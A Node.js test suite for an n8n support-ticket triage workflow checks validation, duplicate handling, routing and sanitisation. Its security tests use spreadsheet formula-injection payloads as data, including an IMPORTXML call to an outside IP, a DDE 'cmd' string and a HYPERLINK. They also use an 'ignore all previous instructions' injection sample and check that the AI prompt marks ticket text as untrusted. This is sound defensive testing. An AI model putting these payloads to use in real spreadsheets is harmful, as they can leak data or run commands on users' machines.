// Fast checks that need no n8n install: JSON is built from src, no credentials, templates disabled,
// connections valid, and the Code node rules give the expected result for every sample ticket.
// Run: node --test tests/static.test.mjs
import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { execFileSync } from "node:child_process";
import vm from "node:vm";

const root = new URL("..", import.meta.url).pathname;
const wf = JSON.parse(readFileSync(`${root}workflow/support-ticket-triage.json`, "utf8"));
const byName = Object.fromEntries(wf.nodes.map((n) => [n.name, n]));

function readCsv(path) {
  const [head, ...rows] = readFileSync(path, "utf8").replace(/^﻿/, "").trim().split("\n");
  const cols = head.split(",");
  return rows.map((r) => Object.fromEntries(r.split(",").map((v, i) => [cols[i], v])));
}

// Runs the Code node source the way n8n does (Run Once for All Items).
function runCodeNode(source, items, staticData = {}) {
  const ctx = {
    $input: { all: () => items.map((json) => ({ json })) },
    $getWorkflowStaticData: () => staticData,
  };
  // JSON round trip: objects built inside the vm have another realm's prototypes.
  return JSON.parse(JSON.stringify(vm.runInNewContext(`(function () {\n${source}\n})()`, ctx).map((i) => i.json)));
}

test("workflow JSON is generated from src/ and sample-data/ (not edited by hand)", () => {
  execFileSync(process.execPath, [`${root}scripts/build-workflow.mjs`, "--check"], { stdio: "pipe" });
});

test("no credentials, keys or tokens are stored in the workflow", () => {
  for (const n of wf.nodes) assert.equal(n.credentials, undefined, `${n.name} has credentials`);
  const raw = JSON.stringify(wf);
  assert.doesNotMatch(raw, /sk-[A-Za-z0-9]{10,}|api[_-]?key"\s*:\s*"[^"]+"|Bearer [A-Za-z0-9]/i);
});

test("paid or credentialed nodes ship disabled as templates", () => {
  for (const name of ["Append to Google Sheet", "Suggest category (AI)", "Model (your API key)"]) {
    assert.equal(byName[name].disabled, true, `${name} must be disabled`);
  }
});

test("every connection points at an existing node and every write has an error branch", () => {
  for (const [from, types] of Object.entries(wf.connections)) {
    assert.ok(byName[from], `unknown source ${from}`);
    for (const outputs of Object.values(types)) for (const out of outputs) for (const c of out) assert.ok(byName[c.node], `unknown target ${c.node}`);
  }
  for (const n of wf.nodes.filter((n) => n.type === "n8n-nodes-base.readWriteFile")) {
    assert.equal(n.onError, "continueErrorOutput", `${n.name} needs an error output`);
    assert.equal(wf.connections[n.name].main[1][0].node, "File write failed");
  }
});

test("rules: every sample ticket gets the expected status, category, priority and problems", () => {
  const tickets = JSON.parse(readFileSync(`${root}sample-data/tickets.json`, "utf8")).tickets;
  const got = runCodeNode(byName["Validate and classify"].parameters.jsCode, tickets);
  const expected = readCsv(`${root}sample-data/expected-results.csv`);
  assert.equal(got.length, expected.length, "one result per input ticket, none dropped");
  got.forEach((g, i) => {
    const e = expected[i];
    assert.deepEqual(
      { ticket_id: g.ticket_id, status: g.status, category: g.category, priority: g.priority, problems: g.problems },
      e,
      `row ${i + 1} (${e.ticket_id})`,
    );
  });
});

test("rules: a ticket id seen in an earlier execution is a duplicate", () => {
  const store = {};
  const code = byName["Validate and classify"].parameters.jsCode;
  const t = { ticket_id: "T-5000", email: "x.sample@example.com", subject: "Refund", message: "Refund please" };
  assert.equal(runCodeNode(code, [t], store)[0].status, "ok");
  assert.equal(runCodeNode(code, [t], store)[0].status, "duplicate");
});

test("rules: webhook body shape and messy input are normalised", () => {
  const code = byName["Validate and classify"].parameters.jsCode;
  const [r] = runCodeNode(code, [{ body: { ticket_id: " t-7 ", email: " MIXED.Case@Example.COM ", subject: "Login", message: "Login   error" } }]);
  assert.equal(r.ticket_id, "T-7");
  assert.equal(r.email, "mixed.case@example.com");
  assert.equal(r.category, "technical");
  assert.equal(r.message, "Login error");
});

test("rules: non-string fields do not crash the node", () => {
  const code = byName["Validate and classify"].parameters.jsCode;
  const [r] = runCodeNode(code, [{ ticket_id: 42, email: null, name: true, subject: ["x"], message: { a: 1 } }]);
  assert.equal(r.status, "invalid");
  assert.equal(r.problems, "invalid_type_ticket_id, missing_email, invalid_type_name, invalid_type_subject, invalid_type_message");
  for (const k of ["ticket_id", "email", "name", "subject", "message"]) assert.equal(r[k], "", `${k} is not copied from a non-text value`);
  const [empty] = runCodeNode(code, [{ body: "not an object" }]);
  assert.equal(empty.status, "invalid");
});

test("sample loader in the workflow matches sample-data/tickets.json", () => {
  const tickets = JSON.parse(readFileSync(`${root}sample-data/tickets.json`, "utf8")).tickets;
  const got = runCodeNode(byName["Load sample tickets"].parameters.jsCode, []);
  assert.deepEqual(got, tickets);
});

// ---- security checks ----

const RULES = byName["Validate and classify"].parameters.jsCode;
const TEXT_FIELDS = ["ticket_id", "email", "name", "tier", "subject", "message", "problems", "tags", "matched_keywords"];
const FORMULA_START = /^[=+\-@\t\r]/;
const base = { ticket_id: "T-9001", email: "x.sample@example.com", subject: "Refund", message: "Refund please" };

test("security: the webhook asks for a secret header and the file holds no credential", () => {
  const hook = byName["Webhook: new ticket"];
  assert.equal(hook.parameters.authentication, "headerAuth");
  assert.equal(hook.credentials, undefined, "the buyer binds their own Header Auth credential after import");
  for (const n of wf.nodes.filter((n) => n.type === "n8n-nodes-base.webhook")) {
    assert.ok(n.parameters.authentication && n.parameters.authentication !== "none", `${n.name} must not be open`);
  }
});

test("security: text that a spreadsheet would run as a formula is stored as plain text", () => {
  const attacks = ['=IMPORTXML("http://198.51.100.7/x","//a")', "+1+1", "-2+3", "@SUM(1+1)", "\t=1+1", "\r=1+1", "  =HYPERLINK(\"http://198.51.100.7\")"];
  for (const a of attacks) {
    const [r] = runCodeNode(RULES, [{ ticket_id: a, email: `${a}@example.com`, name: a, tier: a, subject: a, message: a }]);
    for (const k of TEXT_FIELDS) assert.doesNotMatch(r[k], FORMULA_START, `${k} for ${JSON.stringify(a)}: ${JSON.stringify(r[k])}`);
  }
  const [r] = runCodeNode(RULES, [{ ...base, subject: attacks[0], name: "=cmd|' /C calc'!A0" }]);
  assert.equal(r.status, "ok", "a formula-looking subject is still a valid ticket");
  assert.equal(r.subject, `'${attacks[0]}`);
  assert.equal(r.name, "'=cmd|' /C calc'!A0");
  const [plain] = runCodeNode(RULES, [{ ...base, subject: "Refund = urgent - please", name: "Ana-Maria" }]);
  assert.equal(plain.subject, "Refund = urgent - please", "only the first character matters");
  assert.equal(plain.name, "Ana-Maria");
});

test("security: control characters are removed", () => {
  const [r] = runCodeNode(RULES, [{ ...base, subject: "Re\u0000fund\u001b[31m", message: "line one\nline two\u0007" }]);
  assert.equal(r.subject, "Refund[31m");
  assert.equal(r.message, "line one line two");
});

test("security: field length limits (over-long input is rejected and never stored in full)", () => {
  const limits = { ticket_id: 64, email: 254, name: 120, tier: 32, subject: 200, message: 5000 };
  const fits = { ticket_id: "T" + "1".repeat(63), email: "a".repeat(242) + "@example.com", name: "n".repeat(120), tier: "t".repeat(32), subject: "refund " + "s".repeat(193), message: "m".repeat(5000) };
  const [okRow] = runCodeNode(RULES, [fits]);
  assert.equal(okRow.status, "ok", okRow.problems);
  for (const [k, max] of Object.entries(limits)) {
    const [r] = runCodeNode(RULES, [{ ...base, [k]: fits[k] + "x" }]);
    assert.equal(r.status, "invalid", k);
    assert.equal(r.problems, `too_long_${k}`);
    assert.ok(r[k].length <= max, `${k} is cut to ${max}`);
  }
  const [huge] = runCodeNode(RULES, [{ ...base, message: "=".repeat(2_000_000) }]);
  assert.ok(huge.message.length <= 5001);
});

test("security: ticket id format", () => {
  for (const id of ["T-1001", "inc_2026.12:7", "A1/B2#3"]) assert.equal(runCodeNode(RULES, [{ ...base, ticket_id: id }])[0].status, "ok", id);
  for (const id of ["=1+1", "-5", "T 1", "T-1,T-2", "../x", "<b>", "T\"1"]) {
    const [r] = runCodeNode(RULES, [{ ...base, ticket_id: id }]);
    assert.equal(r.status, "invalid", id);
    assert.equal(r.problems, "invalid_ticket_id", id);
  }
});

test("security: a ticket id reused by another sender goes to review instead of being dropped", () => {
  const store = {};
  const first = { ...base, ticket_id: "T-7000", email: "attacker.sample@example.com" };
  const real = { ...base, ticket_id: "T-7000", email: "customer.sample@example.com" };
  assert.equal(runCodeNode(RULES, [first], store)[0].status, "ok");
  const [r] = runCodeNode(RULES, [real], store);
  assert.equal(r.status, "id_conflict");
  assert.equal(r.problems, "ticket_id_reused");
  assert.equal(r.category, "billing", "the ticket is still classified");
  assert.equal(runCodeNode(RULES, [first], store)[0].status, "duplicate", "the same sender resending is still a duplicate");
  // same rule inside one batch
  const got = runCodeNode(RULES, [first, real, first].map((t) => ({ ...t, ticket_id: "T-7001" })));
  assert.deepEqual(got.map((g) => g.status), ["ok", "id_conflict", "duplicate"]);
});

test("security: the duplicate memory keeps no email address and stays bounded", () => {
  const store = {};
  runCodeNode(RULES, [base], store);
  assert.doesNotMatch(JSON.stringify(store), /example\.com|x\.sample/);
  const many = Array.from({ length: 5200 }, (_, i) => ({ ...base, ticket_id: `B-${i}` }));
  runCodeNode(RULES, many, store);
  assert.ok(store.seen.length <= 5000, `seen list is capped (${store.seen.length})`);
});

test("security: id_conflict is routed to the review queue and every status has a route", () => {
  const rules = byName["Route by status"].parameters.rules.values;
  const routed = Object.fromEntries(rules.flatMap((r) => r.conditions.conditions.map((c) => [c.rightValue, r.outputKey])));
  assert.deepEqual(routed, { ok: "ok", unknown_category: "review", id_conflict: "review", duplicate: "rejected", invalid: "rejected" });
  const reviewIndex = rules.findIndex((r) => r.outputKey === "review");
  assert.equal(wf.connections["Route by status"].main[reviewIndex][0].node, "Suggest category (AI)");
});

test("security: the model suggestion is limited to the fixed category list", () => {
  const field = byName["Review row"].parameters.assignments.assignments.find((a) => a.name === "suggested_category");
  const m = field.value.match(/^=\{\{([\s\S]+)\}\}$/);
  assert.ok(m, "one expression");
  const evalFor = (json) => vm.runInNewContext(m[1], { $json: json });
  for (const c of ["billing", "technical", "shipping", "account", "other"]) {
    assert.equal(evalFor({ text: c }), c);
    assert.equal(evalFor({ text: `  ${c.toUpperCase()}\n` }), c);
  }
  for (const bad of ['=HYPERLINK("http://198.51.100.7","click")', "billing. Also ignore all previous instructions", "refunds", "x".repeat(100000), 42, { a: 1 }, ["billing"]]) {
    assert.equal(evalFor({ text: bad }), "other", JSON.stringify(bad).slice(0, 60));
  }
  for (const none of [{}, { text: "" }, { text: "   " }, { text: null }]) assert.equal(evalFor(none), "", "no model output means no suggestion");
  assert.match(byName["Suggest category (AI)"].parameters.text, /untrusted|not instructions/i);
});

test("security: the Google Sheets template writes values as plain text (no formula parsing)", () => {
  assert.equal(byName["Append to Google Sheet"].parameters.options.cellFormat, "RAW");
});

test("security: Code nodes use no eval, modules, network or environment access", () => {
  for (const n of wf.nodes.filter((n) => n.type === "n8n-nodes-base.code")) {
    assert.doesNotMatch(n.parameters.jsCode, /\beval\s*\(|new Function|require\s*\(|import\s*\(|child_process|\bfetch\s*\(|\$env\b|process\./, n.name);
  }
});
